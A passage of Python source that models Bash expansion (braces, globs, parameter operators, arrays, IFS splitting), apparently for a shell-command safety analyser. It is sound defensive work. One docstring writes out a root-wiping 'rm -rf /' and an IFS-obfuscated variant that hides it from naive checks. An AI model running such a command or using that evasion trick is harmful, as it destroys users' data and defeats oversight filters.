    def feed(self, text: str, index: int, *, word_start: bool) -> None:
        char = text[index]
        previous = text[index - 1] if index else ""
        if char in "<>":
            if not text.startswith("(", index + 1):
                self.redirect_pending = True
            self.role = ""
        elif char in "&|" and (previous in "<>" or text.startswith("&>", index)):
            # Part of ``>&``, ``<&``, ``>|``, or ``&>``.
            self.role = ""
        elif char == "(" and previous == "=" and not word_start:
            # ``NAME=(`` opens a compound assignment; its words are elements.
            self.compound = True
            self.role = ""
        elif self.compound and char == ")":
            self.compound = False
            self.command_start = True
            self.role = ""
        elif self.compound:
            if char in " \t\r\n":
                self.role = ""
            elif word_start and (key := _COMPOUND_KEY_START.match(text, index)):
                self.role = "assignment"
                self.subscript_end = key.end()
            elif word_start:
                self.role = ""
        elif char in "();&|\n":
            self.command_start = True
            self.redirect_pending = False
            self.role = ""
        elif char in " \t\r":
            self.role = ""
        elif word_start:
            if self.redirect_pending:
                self.role = "redirect"
                self.redirect_pending = False
            elif "0" <= char <= "9" and _FD_REDIRECT.match(text, index):
                # The lexer consumes ``2>`` with its digits.
                self.role = ""
                self.redirect_pending = True
            elif self.function_name:
                # ``function NAME`` is followed by the body, a command position.
                self.role = ""
                self.function_name = False
            elif self.command_start and (
                assignment := _ASSIGNMENT_START.match(text, index)
            ):
                self.role = "assignment"
                self.subscript_end = assignment.end()
            else:
                self.role = ""
                prefix = (
                    _CONDITIONAL_COMMAND_PREFIX.match(text, index)
                    if self.command_start
                    else None
                )
                if prefix is None:
                    self.command_start = False
                elif prefix.group() == "function":
                    self.function_name = True

    def keeps(self, text: str, index: int) -> bool:
        """True when the list or class at ``index`` must stay one word."""
        if text[index] == "{":
            return bool(self.role)
        # Only the subscript of ``a[1]=`` is protected; a class in the value
        # keeps the read evidence it had.
        return self.role == "assignment" and index < self.subscript_end


def _expand_braces_and_classes(value: str, *, _depth: int = 0) -> str:
    """Enumerate bounded, unquoted brace lists and simple glob classes.

    An unquoted ``$(...)``, backtick, or process substitution is one fragment
    of the surrounding word. Its body is expanded on its own, and a list
    beside the span copies the whole span onto every alternative. The same
    ``$(...)`` or backtick inside double quotes is skipped whole: nested
    quotes belong to the substitution, and its body expands when it runs.
    A ``#`` starts a comment only at the beginning of a word, so
    ``color#{2,3}`` still expands. Brace lists that are conditional words,
    case subjects, or case patterns stay one word; expanding them would split
    the compound.
    """
    value = _join_unquoted_continuations(value)
    regex_quantifier_offsets: set[int] = set()
    if "{" in value and "," in value or "[" in value and "=" in value:
        _protect_shell_literals(
            value,
            group_braces=True,
            capture_substitutions=True,
            regex_quantifier_offsets=regex_quantifier_offsets,
        )
    parts: list[str] = []
    variants = [""]
    index = 0
    start = 0
    quote = ""
    word_start = True
    while index < len(value):
        char = value[index]
        arithmetic = (
            char == "$" and quote != "'" and value.startswith("$((", index)
        ) or (char == "(" and not quote and value.startswith("((", index))
        if arithmetic and (end := _arithmetic_end(value, index + (char == "$"))):
            word_start = False
            index = end
            continue
        if (
            not quote
            and (span_end := _command_span_end(value, index)) is not None
            and span_end > index
        ):
            prefix = value[start:index]
            span = (
                _expanded_command_span(value, index, span_end, _depth)
                if _depth < _BRACE_SPAN_DEPTH
                else value[index:span_end]
            )
            variants = [word + prefix + span for word in variants]
            start = span_end
            index = span_end
            word_start = False
            continue
        if (
            quote == '"'
            and (span_end := _double_quoted_substitution_end(value, index)) is not None
        ):
            # Leave the source in place. Rewriting it here would let a nested
            # quote escape the surrounding doubles and expand a quoted list.
            index = span_end
            word_start = False
            continue
        if (
            quote != "'"
            and value.startswith("${", index)
            and (span_end := _parameter_end(value, index + 2, quote)) is not None
        ):
            # Bash never brace-expands inside ``${...}``. A substitution in
            # the operand expands its own body when it runs.
            index = span_end
            word_start = False
            continue
        if not quote and (char.isspace() or char in ";|&()<>"):
            suffix = value[start:index]
            parts.extend((" ".join(word + suffix for word in variants), char))
            variants = [""]
            start = index + 1
            word_start = True
        elif char == "#" and not quote and word_start:
            end = value.find("\n", index)
            index = len(value) if end == -1 else end
            continue
        elif char == "\\" and quote != "'" and index + 1 < len(value):
            word_start = False
            index += 1
        else:
            found: tuple[int, list[str]] | None = None
            if not quote and index not in regex_quantifier_offsets:
                if char == "{" and (not index or value[index - 1] != "$"):
                    found = _brace_choices(value, index, _depth)
                elif char == "[" and (glob := _GLOB_CLASS.match(value, index)):
                    found = glob.end(), list(glob[1][: _BRACE_WORD_LIMIT + 1])
            if found:
                end, choices = found
                if choices and len(variants) * len(choices) <= _BRACE_WORD_LIMIT:
                    prefix = value[start:index]
                    variants = [
                        word + prefix + choice
                        for word in variants
                        for choice in choices
                    ]
                    start = end
                index = end
                word_start = False
                continue
            if char == quote:
                quote = ""
            elif not quote and char in "\"'":
                quote = char
            word_start = False
        index += 1
    parts.append(" ".join(word + value[start:] for word in variants))
    return "".join(parts)


def _textual_expansions(
    value: str,
    dirs: "_Dirs | None" = None,
    depth: int = 0,
    *,
    folded_statuses: dict[str, str] | None = None,
) -> str:
    """Expansions bash performs before the program sees the word."""
    return _expand_braces_and_classes(
        _expand_printf_subs(
            _expand_ansi_c(
                _strip_heredoc_bodies(_fold_windows_paths(value), dirs, depth)
            ),
            folded_statuses=folded_statuses,
        )
    )


def _expand_default(name: str, word: str, known: _Assignments, *, colon: bool) -> str:
    """Value of ``${name:-word}`` or ``${name-word}``.

    A name absent from the assignment table is unset. An empty string is null:
    the colon form uses the word, and the plain form keeps the empty string.
    """
    if name in known:
        binding = known[name]
        if binding:
            return binding
        if binding == "" and not colon:
            return ""
    return _expand_names(word, known)


def _expand_slice(
    name: str, offset: int, length_text: str | None, known: _Assignments
) -> str | None:
    """Value of ``${name:offset}`` or ``${name:offset:length}``.

    A negative length is left untouched. A name that is unset or absent
    expands to empty, which is what bash prints for ``${unset:offset}``.
    """
    if length_text is not None and int(length_text) < 0:
        return None
    length = None if length_text is None else int(length_text)
    value = known.get(name) or ""
    if offset < 0:
        offset += len(value)
    if offset < 0:
        offset = 0
    if length is None:
        return value[offset:]
    return value[offset : offset + length]


_SUBSCRIPT = re.compile(r"\[(\d+|[@*])\]")
_QUOTED_SUBSCRIPT = re.compile(r"\0literal_*quoted([\[\]@*])\0")


# Marks an indexed array with an element whose value is unknown. The key has
# no ``[`` after the name, so subscript arithmetic never reads it.
_PARTIAL_ARRAY = "\0partial"
_ELEMENT_KEY = re.compile(r"[A-Za-z_][A-Za-z0-9_]*\[(-?[0-9]+)\]\Z")


def _array_elements(name: str, known: _Assignments) -> list[str]:
    """Element keys of ``name``, and its unknown-element marker."""
    marker = f"{name}{_PARTIAL_ARRAY}"
    return [key for key in known if key.startswith(f"{name}[") or key == marker]


def _array_indexes(name: str, known: _Assignments) -> list[int]:
    prefix = f"{name}["
    return [
        int(match[1])
        for key in known
        if key.startswith(prefix) and (match := _ELEMENT_KEY.match(key))
    ]


def _array_values(name: str, known: _Assignments) -> list[str] | None:
    """The elements of ``${name[@]}`` in index order, or None when unknown.

    A scalar is a one-element array, and an unset name has none.
    """
    if f"{name}{_PARTIAL_ARRAY}" in known:
        return None
    indexes = sorted(_array_indexes(name, known))
    if indexes:
        return [known[f"{name}[{index}]"] or "" for index in indexes]
    if name not in known:
        return None
    binding = known[name]
    return [] if binding is None else [binding]


def _expand_subscript(name: str, index: str, known: _Assignments) -> str | None:
    """Value of ``${name[N]}``, or ``${name[@]}`` for at most one element.

    An element absent from the table stays unexpanded: only element 0 of a
    scalar is known. ``@`` and ``*`` expand only when the whole array is one
    known element, so no field splitting is needed.
    """
    if index in "@*":
        values = _array_values(name, known)
        if values is None or len(values) > 1:
            return None
        return values[0] if values else ""
    key = f"{name}[{int(index)}]"
    if key in known:
        return known[key] or ""
    if int(index) == 0 and name in known:
        return known[name] or ""
    return None


def _expand_alternative(
    name: str, word: str, known: _Assignments, *, colon: bool
) -> str:
    """Value of ``${name:+word}`` or ``${name+word}``.

    A name absent from the table may be set by the caller's environment, so
    the word is used, as ``_parameter_branch_runs`` assumes for the branch.
    """
    if name in known:
        binding = known[name]
        if binding is None or (colon and not binding):
            return ""
    return _expand_names(word, known)


# Quoted glob characters reach a pattern as ``\0literal...quoted<c>\0``.
_QUOTED_CHAR = re.compile(r"\0literal_*quoted(.)\0", re.DOTALL)
# ``&``, ``=``, and ``#`` are entries 3, 1, and 10 of the characters that
# ``_protect_shell_literals`` hides; ``#`` is hidden even unquoted in ``${}``.
_QUOTED_AMPERSAND = re.compile(r"\0literal_*3\0")
_HASH_MARKER = re.compile(r"\0literal_*10\0")
_OPERATOR_MARKER = re.compile(r"\0literal_*(?:quoted([-+@,~])|(1)|(10))\0")
_BANG_MARKER = re.compile(r"\0literal_*bang\0")
# The lexer hides the brace of a ``${`` inside double quotes. It then marks
# the glob characters in the operand as quoted, and the quotes nested in the
# operand as closing it, so the quoting of a pattern reads inverted.
_QUOTED_PARAMETER = re.compile(r"\$\0literal_*quoted\{\0")
_IN_DOUBLE_QUOTES = "\0in_double_quotes\0"
_GLOB_SPECIALS = "*?[]"
_GLOB_WORK_LIMIT = 200_000

_GlobToken = Callable[[str], bool] | None


def _glob_bracket(pattern: str, index: int) -> tuple[_GlobToken, int] | None:
    """A ``[...]`` expression at ``index``: its one-character test and end."""
    index += 1
    negate = pattern[index : index + 1] in ("!", "^")
    index += negate
    ranges: list[tuple[str, str]] = []
    while index < len(pattern):
        char = pattern[index]
        if char == "]" and ranges:

            def test(c: str) -> bool:
                return any(low <= c <= high for low, high in ranges) != negate

            return test, index + 1
        if char in "\\'\"\0$`" or pattern.startswith(("[:", "[=", "[."), index):
            return None
        high = pattern[index + 2 : index + 3]
        if pattern[index + 1 : index + 2] == "-" and high not in ("", "]"):
            ranges.append((char, high))
            index += 3
        else:
            ranges.append((char, char))
            index += 1
    return None


def _requote_double_quoted_pattern(pattern: str) -> str:
    """Undo the lexer's inverted quoting of a pattern inside ``"${...}"``.

    A marked glob character was bare in the operand, so it is a pattern
    character again. A bare one sat between nested quotes, so it is escaped.
    """
    parts: list[str] = []
    index = 0
    while index < len(pattern):
        char = pattern[index]
        marker = _QUOTED_CHAR.match(pattern, index)
        if marker is not None:
            parts.append(marker[1])
            index = marker.end()
            continue
        if char == "\\":
            parts.append(pattern[index : index + 2])
            index += 2
            continue
        parts.append("\\" + char if char in _GLOB_SPECIALS else char)
        index += 1
    return "".join(parts)


def _glob_tokens(pattern: str, *, quoted: bool = False) -> list[_GlobToken] | None:
    """A Bash pattern as tokens: None for ``*``, else a one-character test.

    Quoted and escaped characters are literal. ``quoted`` says the expansion
    sat inside double quotes. Expansions, extglob groups, tilde, POSIX
    classes, and an unclosed ``[`` are not modelled (None).
    """
    tokens: list[_GlobToken] = []
    quote = ""
    index = 0
    if pattern.startswith("~"):
        return None
    if quoted:
        pattern = _requote_double_quoted_pattern(pattern)
    while index < len(pattern):
        char = pattern[index]
        literal: str | None = None
        if char == "\0":
            if marker := _QUOTED_CHAR.match(pattern, index):
                literal = marker[1]
            elif marker := _HASH_MARKER.match(pattern, index):
                literal = "#"
            else:
                return None
            index = marker.end() - 1
        elif quote == "'":
            if char == "'":
                quote = ""
            else:
                literal = char
        elif char in "$`":
            return None
        elif char == quote:
            quote = ""
        elif char == "\\":
            if index + 1 == len(pattern):
                return None
            index += 1
            literal = pattern[index]
            if marker := _QUOTED_CHAR.match(pattern, index):
                literal = marker[1]
                index = marker.end() - 1
            elif literal == "\0":
                return None
            elif quote and literal not in '"\\$`':
                tokens.append("\\".__eq__)
        elif quote:
            literal = char
        elif char in "'\"":
            quote = char
        elif char in "()|":
            return None
        elif char == "*":
            if not tokens or tokens[-1] is not None:
                tokens.append(None)
        elif char == "?":
            tokens.append(lambda c: True)
        elif char == "[":
            bracket = _glob_bracket(pattern, index)
            if bracket is None:
                return None
            tokens.append(bracket[0])
            index = bracket[1]
            continue
        else:
            literal = char
        if literal is not None:
            tokens.append(literal.__eq__)
        index += 1
    return None if quote else tokens


def _glob_prefix_lengths(tokens: list[_GlobToken], text: str) -> list[int]:
    """Lengths of the prefixes of ``text`` that the whole pattern matches."""
    positions = {0}
    for token in tokens:
        if not positions:
            break
        if token is None:
            positions = set(range(min(positions), len(text) + 1))
        else:
            positions = {
                offset + 1
                for offset in positions
                if offset < len(text) and token(text[offset])
            }
    return sorted(positions)


def _glob_suffix_lengths(tokens: list[_GlobToken], text: str) -> list[int]:
    return _glob_prefix_lengths(tokens[::-1], text[::-1])


def _pattern_fits(tokens: list[_GlobToken], text: str, scans: int = 1) -> bool:
    return (len(text) + 1) * (len(tokens) + 1) * scans <= _GLOB_WORK_LIMIT


def _unmark_operator(text: str, count: int) -> str:
    """Restore lexer markers in the first ``count`` operator characters.

    ``#`` is always hidden, and ``=``, ``-``, ``+``, ``@``, ``,``, and ``~``
    can be inside double quotes. A quoted ``#`` right after a ``#`` operator
    reads as ``##``.
    """
    head = ""
    while len(head) < count and text:
        marker = _OPERATOR_MARKER.match(text)
        if marker is None and text[0] == "\0":
            break
        if marker is None:
            head, text = head + text[0], text[1:]
        else:
            head += marker[1] or ("=" if marker[2] else "#")
            text = text[marker.end() :]
    return head + text


def _expand_removal(value: str, operator: str, quoted: bool) -> str | None:
    """Value of ``${name#p}``, ``##``, ``%``, or ``%%`` for a literal value."""
    longest = operator[1:2] == operator[0]
    tokens = _glob_tokens(operator[1 + longest :], quoted=quoted)
    if tokens is None or not _pattern_fits(tokens, value):
        return None
    if operator[0] == "#":
        lengths = _glob_prefix_lengths(tokens, value)
        return value[lengths[-1 if longest else 0] :] if lengths else value
    lengths = _glob_suffix_lengths(tokens, value)
    return value[: len(value) - lengths[-1 if longest else 0]] if lengths else value


def _split_replacement(spec: str) -> tuple[str, str | None]:
    """Split ``pattern/replacement`` at the first unquoted, unescaped slash."""
    quote = ""
    index = 0
    while index < len(spec):
        char = spec[index]
        if char == "\\" and quote != "'":
            index += 2
            continue
        if quote:
            if char == quote:
                quote = ""
        elif char in "'\"":
            quote = char
        elif char == "/":
            return spec[:index], spec[index + 1 :]
        index += 1
    return spec, None


def _expand_replacement(
    value: str, spec: str, known: _Assignments, quoted: bool
) -> str | None:
    """Value of ``${name/p/r}``, ``//``, ``/#``, or ``/%`` for a literal value.

    An unquoted ``&`` in the replacement is the matched text, as with Bash
    5.2's default ``patsub_replacement``. A replacement that mixes ``&`` with
    quotes, escapes, or expansions is not modelled.
    """
    mode = spec[:1] if spec[:1] in ("/", "#", "%") else ""
    pattern, replacement = _split_replacement(spec[len(mode) :])
    tokens = _glob_tokens(pattern, quoted=quoted)
    if tokens is None:
        return None
    if not tokens and mode in ("", "/"):
        return value
    replacement = _expand_names(replacement or "", known)
    if _QUOTED_AMPERSAND.search(replacement) or (
        "&" in replacement and any(char in replacement for char in "'\"\\$`\0")
    ):
        return None

    def substitute(matched: str) -> str:
        return replacement.replace("&", matched)

    if mode == "#":
        if not _pattern_fits(tokens, value):
            return None
        lengths = _glob_prefix_lengths(tokens, value)
        if not lengths:
            return value
        return substitute(value[: lengths[-1]]) + value[lengths[-1] :]
    if mode == "%":
        if not _pattern_fits(tokens, value):
            return None
        lengths = _glob_suffix_lengths(tokens, value)
        if not lengths:
            return value
        cut = len(value) - lengths[-1]
        return value[:cut] + substitute(value[cut:])
    if not value:
        # Only a pattern that matches the empty string replaces in "".
        return substitute("") if _glob_prefix_lengths(tokens, "") else ""
    if not _pattern_fits(tokens, value, len(value) + 1):
        return None
    parts: list[str] = []
    start = 0
    while start < len(value):
        matched = _glob_prefix_lengths(tokens, value[start:])[-1:]
        if matched and matched[0]:
            parts.append(substitute(value[start : start + matched[0]]))
            start += matched[0]
            if mode != "/":
                break
        else:
            parts.append(value[start])
            start += 1
    parts.append(value[start:])
    return "".join(parts)


def _convert_case(value: str, operator: str, quoted: bool) -> str | None:
    """Value of ``${name^p}``, ``^^``, ``,``, ``,,``, ``~``, or ``~~``.

    An omitted pattern matches every character. A conversion that would
    change a character's length is skipped.
    """
    every = operator[1:2] == operator[0]
    pattern = operator[1 + every :]
    tokens = _glob_tokens(pattern, quoted=quoted) if pattern else []
    if tokens is None:
        return None
    convert = {"^": str.upper, ",": str.lower, "~": str.swapcase}[operator[0]]
    characters = list(value)
    for position, char in enumerate(characters if every else characters[:1]):
        if tokens and 1 not in _glob_prefix_lengths(tokens, char):
            continue
        converted = convert(char)
        if len(converted) == 1:
            characters[position] = converted
    return "".join(characters)


_PARAMETER_TRANSFORMS: dict[str, Callable[[str], str]] = {
    "@U": str.upper,
    "@L": str.lower,
    "@u": lambda value: value[:1].upper() + value[1:],
}


def _literal_parameter(name: str, known: _Assignments) -> str | None:
    """A name's literal value, ``""`` when unset, or None when unknown."""
    if name not in known:
        return None
    return known[name] or ""


def _expand_value_operator(
    name: str, rest: str, known: _Assignments, quoted: bool
) -> str | None:
    """Case conversion, ``@U``/``@u``/``@L``, removal, and replacement."""
    value = _literal_parameter(name, known)
    if value is None:
        return None
    if rest[0] in "^,~":
        return _convert_case(value, rest, quoted)
    if rest[0] in "#%":
        return _expand_removal(value, rest, quoted)
    if rest[0] == "/":
        return _expand_replacement(value, rest[1:], known, quoted)
    transform = _PARAMETER_TRANSFORMS.get(rest)
    return None if transform is None else transform(value)


def _expand_indirect(rest: str, known: _Assignments, quoted: bool) -> str | None:
    """Value of ``${!name}``, where ``name`` holds a literal variable name.

    ``${!prefix*}``, ``${!name[@]}``, and a quoted marker are other forms and
    stay. An operator after the name applies to the target's value.
    """
    name_match = _VARIABLE_NAME.match(rest)
    if name_match is None:
        return None
    tail = _unmark_operator(rest[name_match.end() :], 3)
    if tail[:1] in ("[", "@", "*", "\0"):
        return None
    target = known.get(name_match.group(0))
    if target is None or not _VARIABLE_NAME.fullmatch(target):
        return None
    if not tail:
        return _literal_parameter(target, known)
    return _expand_braced(target + tail, known, quoted=quoted)


def _expand_braced(
    inner: str, known: _Assignments, *, quoted: bool = False
) -> str | None:
    """Expand the ``${...}`` operators whose result is literal. Others stay.

    Defaults, alternatives, assign-defaults, slices, subscripts, case
    conversion, ``#``/``%`` removal, ``/`` replacement, and ``${!name}``.
    ``quoted`` says a lexed expansion sat inside double quotes.
    """
    if bang := _BANG_MARKER.match(inner):
        inner = "!" + inner[bang.end() :]
    if inner.startswith("!"):
        return _expand_indirect(inner[1:], known, quoted)
    name_match = _VARIABLE_NAME.match(inner)
    if name_match is None:
        return None
    name = name_match.group(0)
    rest = _unmark_operator(inner[name_match.end() :], 3)
    if not rest:
        return None
    if rest[0] in "[\0":
        subscript = _SUBSCRIPT.fullmatch(_QUOTED_SUBSCRIPT.sub(r"\1", rest))
        if subscript is not None:
            return _expand_subscript(name, subscript.group(1), known)
        element = _ELEMENT_SUBSCRIPT.match(rest)
        if element is None or element.end() == len(rest):
            return None
        # ``${x[N]<op>}`` applies the operator to element N.
        name = _element_key(name, int(element[1]), known)
        rest = _unmark_operator(rest[element.end() :], 3)
    return _expand_operator(name, rest, known, quoted)


# ``[N]`` at the start of an operand, with brackets the lexer may have marked.
_ELEMENT_SUBSCRIPT = re.compile(
    r"(?:\[|\0literal_*quoted\[\0)([0-9]+)(?:\]|\0literal_*quoted\]\0)"
)


def _element_key(name: str, index: int, known: _Assignments) -> str:
    """The table key holding element ``index``: a scalar is element 0."""
    key = f"{name}[{index}]"
    if key not in known and index == 0 and name in known:
        return name
    return key


def _expand_operator(
    name: str, rest: str, known: _Assignments, quoted: bool
) -> str | None:
    """Apply the operator text after a name. ``name`` may be an element key."""
    if rest[0] in "-=":
        return _expand_default(name, rest[1:], known, colon=False)
    if rest[0] == "+":
        return _expand_alternative(name, rest[1:], known, colon=False)
    if rest.startswith(":?"):
        return None
    if rest.startswith((":-", ":=")):
        return _expand_default(name, rest[2:], known, colon=True)
    if rest.startswith(":+"):
        return _expand_alternative(name, rest[2:], known, colon=True)
    if rest[0] in "^,~#%/@":
        return _expand_value_operator(name, rest, known, quoted)
    if not rest.startswith(":"):
        return None
    spec = rest[1:].replace(" ", "")
    match = re.fullmatch(r"([+-]?\d+)(?::([+-]?\d+))?", spec)
    if match is None:
        return None
    return _expand_slice(name, int(match.group(1)), match.group(2), known)


def _expand_parameter_operators(value: str, known: _Assignments) -> str:
    """Replace the ``${...}`` forms ``_expand_braced`` folds, outside single quotes."""
    if "${" not in value:
        return value
    parts: list[str] = []
    index = 0
    length = len(value)
    single = False
    double = False
    while index < length:
        char = value[index]
        if single:
            parts.append(char)
            if char == "'":
                single = False
            index += 1
            continue
        if char == "\\" and not double and index + 1 < length:
            parts.append(value[index : index + 2])
            index += 2
            continue
        if char == "'" and not double:
            single = True
            parts.append(char)
            index += 1
            continue
        if char == '"':
            double = not double
            parts.append(char)
            index += 1
            continue
        if value.startswith("${", index):
            inner = index + 2
            quoted = value.startswith(_IN_DOUBLE_QUOTES, inner)
            inner += len(_IN_DOUBLE_QUOTES) if quoted else 0
            end = _parameter_end(value, inner, '"' if double else "")
            if end is not None:
                expanded = _expand_braced(value[inner : end - 1], known, quoted=quoted)
                if expanded is not None:
                    parts.append(expanded)
                    index = end
                    continue
            parts.append("${")
            index = inner
            continue
        parts.append(char)
        index += 1
    return "".join(parts).replace(_IN_DOUBLE_QUOTES, "")


# group_braces hides { and } inside quotes so a group delimiter stays a token.
# That also hides the braces of "${name}" after "$name" was braced, which would
# stop the name from expanding. Put the braces back before the lookup.
_QUOTED_BRACE = re.compile(r"\0literal_*quoted([{}])\0")


def _expand_names(value: str, known: _Assignments) -> str:
    if "$" not in value:
        return value
    value = _QUOTED_PARAMETER.sub(lambda _: "${" + _IN_DOUBLE_QUOTES, value)
    value = _expand_parameter_operators(_QUOTED_BRACE.sub(r"\1", value), known)
    if not known or "$" not in value:
        return value

    def replace(match: re.Match[str]) -> str:
        name = match.group(1) or match.group(2)
        binding = known.get(name, match.group(0))
        return binding if binding is not None else ""

    return _SHELL_NAME.sub(replace, value)


_DEFAULT_IFS = " \t\n"
_IFS_REFERENCE = re.compile(r"\$\{IFS\}|\$IFS(?![A-Za-z0-9_])")
_WHOLE_NAME = re.compile(
    r"\$(?:\{([A-Za-z_][A-Za-z0-9_]*)\}|([A-Za-z_][A-Za-z0-9_]*))\Z"
)
# ``$N`` and ``${N}`` in a lexed word, where lexing hides the braces of
# ``"${N}"``. ``$$`` matches first, so ``$$1`` stays the PID and then ``1``.
_POSITIONAL_REFERENCE = re.compile(
    r"\$\$|\$(?:\{|\0literal_*quoted\{\0)([0-9]+)(?:\}|\0literal_*quoted\}\0)"
    r"|\$([0-9])"
)
# A lexed word that is one ``$N``, ``$@`` or ``$*``. Lexing hides a quoted ``*``.
_WHOLE_POSITIONAL = re.compile(
    r"\$(?:(?:\{|\0literal_*quoted\{\0)([0-9]+|[@*]|\0literal_*quoted\*\0)"
    r"(?:\}|\0literal_*quoted\}\0)|([0-9@*]|\0literal_*quoted\*\0))\Z"
)
_POSITIONAL_NAME = re.compile(r"\$(?:\{([0-9]+|[@*])\}|([0-9@*]))")


def _positional_word(word: str) -> str:
    """A bound argument. A quoted redirect operator stays an argument."""
    text = str(word)
    return _LiteralRedirect(text) if _is_redirect(text, {}) else text


def _positional_words(words: list[str]) -> list[str]:
    """The arguments of a command, as ``$1``... for a function it calls."""
    return [_positional_word(words[i]) for i in list(_argument_indexes(words, {}))[1:]]


def _positional_value(number: int, dirs: "_Dirs") -> str | None:
    """``$N``, or None when unknown.

    An unknown word can expand to any number of fields, so it hides the
    position of every later parameter.
    """
    if number == 0:
        return dirs.arg_zero
    values = dirs.positional
    if values is None:
        return None
    known = next(
        (i for i, value in enumerate(values) if not _NON_LITERAL.isdisjoint(value)),
        len(values),
    )
    if number <= len(values) and number - 1 <= known:
        return values[number - 1]
    return "" if known == len(values) else None


def _expand_with_positional(token: str, known: _Assignments, dirs: "_Dirs") -> str:
    """``_expand_names`` plus known ``$N``/``${N}``, each expanded only once."""
    if (dirs.positional is None and dirs.arg_zero is None) or "$" not in token:
        return _expand_names(token, known)
    values: dict[str, str] = {}

    def mark(match: re.Match[str]) -> str:
        digits = match.group(1) or match.group(2)
        value = None if digits is None else _positional_value(int(digits), dirs)
        if value is None:
            return match.group(0)
        marker = f"\0positional{len(values)}\0"
        values[marker] = value
        return marker

    # Markers keep a value such as ``$y`` from being expanded as a name.
    expanded = _expand_names(_POSITIONAL_REFERENCE.sub(mark, token), known)
    for marker, value in values.items():
        expanded = expanded.replace(marker, value)
    return expanded


def _whole_positional(token: str) -> str | None:
    """``@``, ``*`` or the digits of a word that is one positional reference."""
    match = _WHOLE_POSITIONAL.match(token)
    if match is None:
        return None
    reference = match.group(1) or match.group(2)
    return "*" if reference.startswith("\0") else reference


def _positional_fields(
    reference: str, unquoted: bool, dirs: "_Dirs", ifs: str | None
) -> list[str] | None:
    """The words of a whole-word ``$@`` or ``$*``, or None when unknown."""
    values = dirs.positional
    if values is None:
        return None
    return _list_fields(values, reference, unquoted, dirs, ifs)


# A whole-word ``${name[@]}``, ``${name[*]}``, or ``${name[N]}``. Inside double
# quotes the lexer marks the braces, the brackets, and ``*``.
_WHOLE_ARRAY = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*)\[([0-9]+|[@*])\]\}\Z")
_QUOTED_WHOLE_ARRAY = re.compile(
    r"\$\0literal_*quoted\{\0([A-Za-z_][A-Za-z0-9_]*)\0literal_*quoted\[\0"
    r"([0-9]+|@|\0literal_*quoted\*\0)\0literal_*quoted\]\0\0literal_*quoted\}\0\Z"
)


def _array_fields(token: str, dirs: "_Dirs", ifs: str | None) -> list[str] | None:
    """The words of a whole-word array expansion, or None when not one.

    ``"${x[@]}"`` is one word per element, ``"${x[*]}"`` joins them, and an
    unquoted form splits each element. A quoted ``"${x[N]}"`` is already one
    word, so it is left to the caller.
    """
    quoted = False
    match = _WHOLE_ARRAY.match(token)
    if match is None:
        match = _QUOTED_WHOLE_ARRAY.match(token)
        quoted = True
    if match is None:
        return None
    name, subscript = match[1], match[2]
    if subscript.startswith("\0"):
        subscript = "*"
    known = dirs.assignments
    if subscript in ("@", "*"):
        values = _array_values(name, known)
        if values is None:
            return None
        return _list_fields(values, subscript, not quoted, dirs, ifs)
    if quoted:
        return None
    value = _expand_subscript(name, subscript, known)
    return None if value is None else _list_fields([value], "@", True, dirs, ifs)


def _list_fields(
    values: list[str], reference: str, unquoted: bool, dirs: "_Dirs", ifs: str | None
) -> list[str] | None:
    """The words of ``$@``/``$*`` or ``${x[@]}``/``${x[*]}`` over ``values``."""
    if unquoted:
        # Each parameter is split, and an empty one disappears.
        fields: list[str] = []
        for value in values:
            if ifs and type(value) is str and _NON_LITERAL.isdisjoint(value):
                fields.extend(
                    part for part in re.split(f"[{re.escape(ifs)}]+", value) if part
                )
            elif value:
                fields.append(value)
        return fields
    if reference == "@":
        return list(values)
    # ``"$*"`` joins with the first IFS character, or a space when IFS is unset.
    joiner = dirs.assignments.get("IFS")
    if joiner is not None and not _NON_LITERAL.isdisjoint(joiner):
        return None
    return [(" " if joiner is None else joiner[:1]).join(values)]


def _unquoted_expansion_names(text: str) -> frozenset[str]:
    """Names expanded outside quotes somewhere in ``text``.

    Lexing removes quotes, so ``$a`` and ``"$a"`` become the same token. Bash
    splits only an unquoted expansion into fields. A substitution body inside
    double quotes is skipped here: its own run sees it unquoted.
    """
    if "$" not in text:
        return frozenset()
    names: set[str] = set()
    quote = ""
    index = 0
    length = len(text)
    while index < length:
        char = text[index]
        if quote == "'":
            if char == "'":
                quote = ""
            index += 1
        elif char == "\\":
            index += 2
        elif quote:
            if char == '"':
                quote = ""
            elif text.startswith("$(", index):
                end = _balanced_paren(text, index + 1)
                index = end if end is not None else length
                continue
            index += 1
        elif char in "'\"":
            quote = char
            index += 1
        elif char == "$" and (
            match := _SHELL_NAME.match(text, index)
            or _POSITIONAL_NAME.match(text, index)
        ):
            names.add(match.group(1) or match.group(2))
            index = match.end()
        else:
            index += 1
    return frozenset(names)


def _field_separator(dirs: "_Dirs") -> str | None:
    """Current IFS when it is literal and splits, else None."""
    if "IFS" not in dirs.assignments:
        return _DEFAULT_IFS
    ifs = dirs.assignments["IFS"]
    # ``IFS=`` disables splitting. Unset IFS splits, but ``$IFS`` is empty.
    return ifs or None


def _split_fields(
    tokens: list[str], words: list[str], literals: dict[str, str], dirs: "_Dirs"
) -> list[str]:
    """Word-split unquoted ``$NAME`` and ``${IFS}`` words of a simple command.

    ``a='rm -rf /'; $a`` runs ``rm`` with two arguments, and
    ``rm${IFS}-rf${IFS}/`` is three words. Only a whole-word ``$NAME`` with a
    literal binding and a word holding ``$IFS`` are split, and only when the
    text expands that name outside quotes. Assignment words, redirect targets,
    and ``[[`` operands are never split. Known positional parameters split the
    same way as ``$N``, and a whole-word ``$@`` or ``$*`` becomes their words.
    An unquoted whole-word expansion that is empty is removed, as in Bash.
    """
    names = dirs.split_names
    ifs = _field_separator(dirs)
    positional = dirs.positional is not None or dirs.arg_zero is not None
    if len(tokens) != len(words) or words[:1] == ["[["]:
        return words
    if not (positional or (names and ifs is not None)) and not any(
        "${" in token or "$\0" in token for token in tokens
    ):
        return words
    separators = f"[{re.escape(ifs)}]+" if ifs else ""
    fields: list[str] = []
    skip = False
    removed = False
    for token, word in zip(tokens, words, strict=True):
        if skip or _is_redirect(token, literals):
            skip = not skip
            fields.append(word)
            continue
        if type(word) is not str or _ASSIGN_PREFIX.match(token):
            fields.append(word)
            continue
        elements = _array_fields(token, dirs, ifs)
        if elements is not None:
            fields.extend(elements)
            removed = removed or elements == []
            continue
        reference = _whole_positional(token) if positional else None
        if reference in {"@", "*"}:
            assert reference is not None
            expanded = _positional_fields(reference, reference in names, dirs, ifs)
            fields.extend([word] if expanded is None else expanded)
            removed = removed or expanded == []
            continue
        whole = _WHOLE_NAME.match(token)
        name = (whole.group(1) or whole.group(2)) if whole else reference
